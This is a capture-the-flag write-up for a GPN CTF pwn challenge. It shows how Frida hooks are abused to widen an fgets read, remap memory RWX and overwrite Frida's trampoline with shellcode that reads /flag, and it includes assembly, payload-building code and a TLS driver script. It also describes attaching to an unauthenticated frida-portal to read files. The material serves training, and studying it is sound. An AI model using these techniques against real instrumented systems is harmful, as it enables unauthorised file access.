# Food Inspector I

- **Category:** PWN (tagged misc/pwn/medium)
- **Difficulty:** Medium (228 points, 18 solves)
- **Event:** GPN CTF / GPN24 (kitctf, `gpn24.ctf.kitctf.de`)
- **Files Provided:** `food-inspector.zip`
- **Tools Used:** `tar`, `file`, `checksec`, Ghidra/objdump, `frida` (client pinned to 17.5.1), pwntools, WSL Ubuntu replica

## Overview

The flag for this one ends with a wink: a little fun with Frida internals, now that you're warmed up, shall we go a little deeper. That tells you most of what you need to know going in. The challenge dresses itself up as a binary pwn — a hardened C program called `app` running a "Luigi's Pizzeria" health inspection dialog — but the actual service you talk to is a Python "inspector" CLI built on Frida, and the bug lives in how that CLI hands you Frida's own machinery. The flag is a Docker bind-mount at `/flag` that the C binary never touches, so the entire solve is about coercing Frida into reading a file the program was never written to read.

I spent a long time treating this as a binary problem, proved it wasn't, found a clean infrastructure bug that turned out to be unreachable remotely, and only then circled back to the one primitive the CLI actually gives you and weaponized it. The redacted flag is `GPNCTF{...}`.

## Initial Recon

First gotcha, and it's cheap: `food-inspector.zip` is not a zip.

```bash
$ file attachments/food-inspector.zip
food-inspector.zip: gzip compressed data
$ tar xzf attachments/food-inspector.zip
```

Inside is a complete Docker setup:

- `app` — the x86-64 C binary, with `app.c` source helpfully included.
- `main.py` — a Python Frida "inspector" CLI.
- `frida/frida-portal` — a stock `frida-portal` binary.
- `libs/libgadget.so` + `libgadget.config` — the Frida Gadget that gets `LD_PRELOAD`ed into `app`.
- `entrypoint.sh`, `Dockerfile`, `pyproject.toml`, `uv.lock`, `test-flag.txt`.

The Dockerfile and entrypoint lay out the whole architecture:

```bash
# entrypoint.sh
./frida-portal -D
socat TCP-LISTEN:1337,reuseaddr,fork,max-children=1 EXEC:'uv run main.py',stderr
```

So `socat` exposes `main.py` on 1337 (443 on the live instance, TLS). `main.py` connects to the portal at `127.0.0.1:27042` (control) and spawns `app` with `LD_PRELOAD=./libs/libgadget.so`. The gadget config tells the gadget to connect back to the portal cluster on `127.0.0.1:27052` and `wait` on load, which is why the inspector can attach before `app` runs and why you start paused.

`main.py` gives you a small command set: `help`, `resume`, `send`/`sendb64`, `listing`, `add <addr>`, `del`, `debug`, `exit`. The interesting one is `add`:

```python
def _build_script(self, address: int):
    return f"""\
const offset = {hex(address)};
const mod = Process.getModuleByName('{NAME}');
const target = mod.base.add(offset);
Interceptor.attach(target, {{
    onEnter: function (args) {{
        console.log("Called function {hex(address)}");
    }}
}});
console.log("Attached hook to {hex(address)}");
"""
```

`add` parses your argument with `int(x, base=0)` and drops it into a fixed Frida script that does nothing but `Interceptor.attach` an empty `onEnter`. That's it. No `File`, no `eval`, no user-controlled JS — the only thing interpolated is `hex(int)` (always `0x[0-9a-f]+`) and the server-fixed `NAME="app"`.

### The binary is clean

I pulled `app` apart expecting the bug to be here. It isn't.

```
RELRO: Full    Stack: Canary    NX: Yes    PIE: Yes    SHSTK: Yes    IBT: Yes
```

Imports are `puts`, `printf`, `fgets`, `strcmp`, `sscanf`, `strcspn`, `setbuf` — no `open`, `read`, or `system`. From `app.c`:

```c
#define BUFFER_SIZE 0x80
char name[BUFFER_SIZE];
char choice[BUFFER_SIZE];

void input(char *buffer, char *prompt) {
    printf("%s> ", prompt);
    fgets(buffer, BUFFER_SIZE, stdin);
    buffer[strcspn(buffer, "\n")] = '\0';
}
```

`fgets` is bounded to `0x80`. Every `printf` of the dialog uses a fixed rodata format string with positional `%1$s` and passes `name` as the argument, never as the format — so no format-string bug. `run_choices` reads a `%d` and bounds it with `--selected < NUM_CHOICES`. There is no overflow, no UAF, no format string in the binary as written. The flag isn't in `app`'s memory either; I scanned the readable maps and it's never there, which kills any leak-based idea. The only thing in this process that can read `/flag` is the Frida agent, via `File.readAllText`.

So the win condition is narrow: either get Frida JS that calls `File`, or get `app` itself to execute code that does `openat`/`read`/`write` on `/flag`. Both routes are blocked by the obvious primitive — the fixed `add` script can't be injected into, and `app` has no file I/O.

## Key Insight

There are two real findings here. One is a trap that works locally and dies remotely; the other is the intended solve.

The trap: `entrypoint.sh` runs `./frida-portal -D` with **no `--control-token`**. The portal control endpoint is completely unauthenticated. `main.py` is just one client of many that could connect. So you can point your own Frida controller at the portal, attach to the `app` node directly, and run any script you like:

```python
dev  = frida.get_device_manager().add_remote_device("127.0.0.1:27042")
pid  = next(p.pid for p in dev.enumerate_processes() if p.name == "app")
sess = dev.attach(pid)
scr  = sess.create_script('send({flag: File.readAllText("/flag")});')
scr.load()   # -> flag{local_test_flag}
```

That works perfectly against a local `docker build` with `test-flag.txt` mounted to `/flag`. It is also useless against the live instance, because both portal ports bind `127.0.0.1` only and kitctf forwards exactly one port to the container's inspector. I scanned three live instances, including a full TCP sweep, and 27042/27052 were never reachable — only the inspector on 443. Clean bug, wrong door. Worth keeping in your pocket for any kitctf instance that does expose 27042, but not the path to this flag.

The intended insight is subtler and it lives entirely in the inspector surface. `add` doesn't just trace — when Frida attaches an `Interceptor` to relocatable code, it inline-patches the target with `e9 <rel32>` (a jump to an RWX trampoline relay page Frida allocates near the module). That has two side effects the challenge wants you to abuse:

1. Hooking inside a function patches *mid-instruction*, mutating whatever instruction stream overlaps those five bytes.
2. To instrument, Frida ensures the relevant pages are RWX — including the page between `app`'s `.bss` and the relay.

Put those together against `input()`'s `fgets(buffer, 0x80, stdin)` and the empty gap above `name`, and you can build a real overflow out of nothing but hooks.

## Exploitation Plan

The plan, once I stopped fighting the binary:

1. Hook offsets `0x1263` and `0x1264` inside `input()`. These patch the `mov esi, 0x80` that supplies the `fgets` size argument. The mutation widens that size dramatically.
2. `del` those two hooks. Critically, unloading the hooks restores the surrounding bytes to something executable again, but the effective oversized-`fgets` behavior survives in a usable form — the buffer-size argument no longer caps at `0x80`.
3. Hook `0x6000` — the page just above `.bss`. This is normally read-only; the act of hooking forces Frida to remap it RWX, bridging `name`/`.bss` to the Frida relay page beyond it.
4. Hook `0x1441` (`run_dialog`). This allocates a trampoline relay and gives me a control-flow site that fires after I enter a name.
5. `resume`, then send a payload through the now-oversized `fgets`: pad from `name` across the (now RWX) gap page into the relay, and land ORW shellcode there.
6. When the `run_dialog` hook fires during the dialog, execution runs through the relay region I overwrote, hits my shellcode, and `openat`/`read`/`write` dumps `/flag` to stdout — which `main.py` faithfully relays back as `[TARGET] Received N bytes:`.

The `name` buffer overflow distance to the relay landing spot worked out to `0x1a08` bytes of padding before the shellcode.

## Walkthrough

### Building a replica

Live instances expire in ~20 minutes and respawning needs the team token, so I built a local replica before touching the remote at all. I copied the container files into a WSL Ubuntu tree, installed `frida==17.5.1` (the version `uv.lock` pins — published 2025-11-05, which incidentally means this handout postdates GPN 2024/2025; the "gpn24" host label is reused and there's no public writeup to crib from), plus pwntools, and confirmed remote and local were identical: same six functions (`_start`, `input`, `run_choices`, `run_dialog`, `init`, `main`), same command set, no hidden win function.

One environment note that cost me time: WSL background processes launched under a Bash session get SIGTERM'd when the session ends, and `/tmp` resets. I ended up launching the portal via PowerShell `Start-Process -WindowStyle Hidden`, logging to a persistent path, and polling the log for completion.

### Characterizing `add` the hard way

Before the overflow idea, I burned a couple of sessions proving the obvious binary paths were dead, and the evidence matters because it's *why* the overflow is the intended route:

- **No JS injection.** `int(x, base=0)` only ever yields a clean integer; `hex()` is always `0x[0-9a-f]+`; `NAME` is fixed. Nothing breaks out of the template.
- **The `e9` write is value-uncontrollable.** I dumped the patched bytes via `/proc/<pid>/mem` after hooking various offsets. The stored pointer is always `0x{preserved-hi}{rel32}e9` — low byte forced to `0xe9`, the rest dictated by Frida's allocator. It can never equal `&name` (ends in `0x00`) or a canonical module pointer. Corrupting dialog `next`/`text` pointers or GOT slots just produces wild pointers and crashes.
- **No CFG hijack.** `objdump` confirms every transfer in `app` is a direct `call` or a PLT `jmp *GOT`, and the GOT is Full RELRO + BIND_NOW (read-only at runtime). The only `jmp *rax` paths go through `GOT[_ITM_*] == NULL`. There's no indirect call through writable data, so even shellcode sitting in the RWX `name` page is never *reached* by normal control flow.

That last point is the one the overflow sidesteps. I'm not redirecting `app`'s control flow into my shellcode — I'm overwriting Frida's own relay page, which Frida itself jumps into when the `run_dialog` hook fires. The instrumentation is the indirect call.

### The hook sequence

The `add 0x1263` / `add 0x1264` pair mutates the `fgets` size immediate. On its own, patching just `0x1263` also corrupts the following `mov rdi, rax`, desynchronizing the stream before `fgets`; the paired hooks plus the subsequent `del` are what leave `input()` as a clean oversized `fgets` rather than a broken instruction. The `add 0x6000` hook is the other half — without it, overflowing past `.bss` faults on the read-only gap page before reaching the relay; hooking it makes Frida remap it RWX so the overflow can run straight through.

The working command stream (this is exactly what drove the solve):

```
add 0x1441
add 0x6000
add 0x1263
add 0x1264
del
3
del
3
resume
sendb64 <base64 of (b"A"*0x1a08 + shellcode)>
exit
```

The two `del`/`3` pairs delete hooks at list position 3 twice — first removing `0x1263`, then `0x1264` (the list reindexes after each removal), leaving `0x1441` and `0x6000` live. The function listing confirms the offsets:

```
0x1140: _start
0x1229: input
0x1293: run_choices
0x1441: run_dialog
0x14b0: init
0x14f7: main
```

### The payload

ORW on `/flag`, assembled and verified by disassembly:

```
sub    rsp, 0x40
xor    eax, eax
movabs rbx, 0x67616c662f         ; "/flag\0"
push   rbx
mov    rsi, rsp
mov    edi, 0xffffff9c           ; AT_FDCWD (-100)
xor    edx, edx
mov    eax, 0x101                ; openat
syscall
mov    edi, eax
mov    rsi, rsp
mov    edx, 0x100
xor    eax, eax                  ; read
syscall
mov    edx, eax
mov    edi, 1
mov    eax, 1                    ; write(1, ...)
syscall
xor    edi, edi
mov    eax, 0x3c                 ; exit
syscall
```

Sent base64-encoded via `sendb64` so the raw bytes survive the line-oriented CLI: `0x1a08` `A`s to fill from `name` across the gap to the relay, then the 72-byte shellcode.

### Pulling the flag

After `resume`, the dialog runs, the `run_dialog` hook fires, execution hits the relay I overwrote, and the shellcode reads `/flag` and writes it to stdout. `main.py` relays it:

```
[TARGET] Received 0xc5 bytes:
GPNCTF{...}              # redacted
```

Run locally first against `test-flag.txt`, then against the live instance, where it returned the real flag. Confirmed.

## Solve Script

Automation mattered here — the CLI is line-oriented over TLS and the instance is short-lived, so I drove it from a command file. The command stream is given above; the driver is a thin TLS-aware sender (`_work/drive_remote_cli.py`) that connects to `host:443`, waits on the `> ` / `Delete hook: ` prompts, and replays each line:

```python
import socket, ssl, select, time, sys
from pathlib import Path

def recv_some(sock, timeout=0.2):
    out, end = bytearray(), time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([sock], [], [], max(0.0, end - time.time()))
        if not r: continue
        try: chunk = sock.recv(65536)
        except ssl.SSLWantReadError: continue
        if not chunk: break
        out.extend(chunk)
    return bytes(out)

def wait_for(sock, needles, timeout=10.0):
    out, end = bytearray(), time.time() + timeout
    while time.time() < end:
        out.extend(recv_some(sock, 0.05))
        if any(n in out for n in needles): return bytes(out)
    return bytes(out)

host, cmds = sys.argv[1], sys.argv[2]
raw  = socket.create_connection((host, 443), timeout=15)
sock = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
sock.setblocking(False)
prompts = [b"> ", b"Delete hook: "]
wait_for(sock, prompts)
for line in Path(cmds).read_text().splitlines():
    if not line or line.startswith("#"): continue
    sock.sendall(line.encode() + b"\n")
    wait_for(sock, prompts)
time.sleep(5)
sys.stdout.buffer.write(recv_some(sock, 1.0))
```

Building the `sendb64` line:

```python
from pwn import asm, shellcraft
from base64 import b64encode

sc = asm(shellcraft.openat(-100, b"/flag", 0) +
         shellcraft.read("rax", "rsp", 0x100) +
         shellcraft.write(1, "rsp", 0x100), arch="amd64")
payload = b"A" * 0x1a08 + sc
print("sendb64 " + b64encode(payload).decode())
```

The folder also carries `exploit_portal.py` (the unauth-portal route, for any deploy that exposes 27042) and `solve_remote_portal.py`/`repro_docker_solve.py` for the local proof of that route. Flag output is redacted.

## Flag Path

1. `tar xzf food-inspector.zip` and study `main.py` + `app.c`.
2. Connect to the inspector (live: TLS on 443).
3. Run the hook sequence: `add 0x1441`, `add 0x6000`, `add 0x1263`, `add 0x1264`, then `del`/`3` twice (deleting the two `input()` hooks). This RWX-remaps the gap page and leaves `fgets` reading well past `0x80`.
4. `resume`.
5. `sendb64` a payload of `0x1a08` filler bytes plus ORW shellcode that `openat`s `/flag`, `read`s it, and `write`s it to stdout.
6. The `run_dialog` hook fires, execution lands in the overwritten Frida relay, and the flag comes back as `[TARGET] Received N bytes:`.

Flag value redacted: `GPNCTF{...}`.

## Lessons Learned

- When a challenge hands you an instrumentation framework, the framework *is* the attack surface. Frida's inline hooking patches code, allocates RWX trampolines, and remaps pages — every one of those is a primitive if you can aim it. The C binary being airtight wasn't a contradiction; it was the point.
- Proving the dead ends dead is what told me where the live one had to be. Once "no JS injection," "uncontrollable write value," and "no indirect call through writable data" were all nailed down, the only remaining lever was the side effects of the hooking itself.
- Mid-instruction hooking is a write primitive. `add` at a function entry traces; `add` one byte into an instruction rewrites the instruction stream. That distinction is the whole challenge.

## Alternatives and Dead Ends

- **Unauthenticated frida-portal (real, but unreachable remotely).** `entrypoint.sh` starts `frida-portal -D` with no control token, so a second controller can attach to `app` and just call `File.readAllText('/flag')`. Proven end-to-end against a local `docker build` (returned `flag{local_test_flag}`). On the live deploy both portal ports bind localhost-only and only the inspector is forwarded; full TCP scans of three instances never found 27042/27052. If you ever see a kitctf instance expose the portal control port, fire that exploit first — it's a one-liner.
- **Binary pwn (all dead).** Format-string pivot, GOT overwrite to `system`, controlled-pointer write to fake a dialog struct, shellcode in `name` reached via CFG hijack — every one fails on Full RELRO/BIND_NOW, CET, the fixed positional formats, or the value-uncontrollable `e9` write. I confirmed each with disassembly and `/proc/<pid>/mem` dumps rather than guessing.
- **Info leak.** Pointless — the flag is never in `app`'s process memory; it lives only on disk, readable solely through Frida's file API or app-side syscalls.
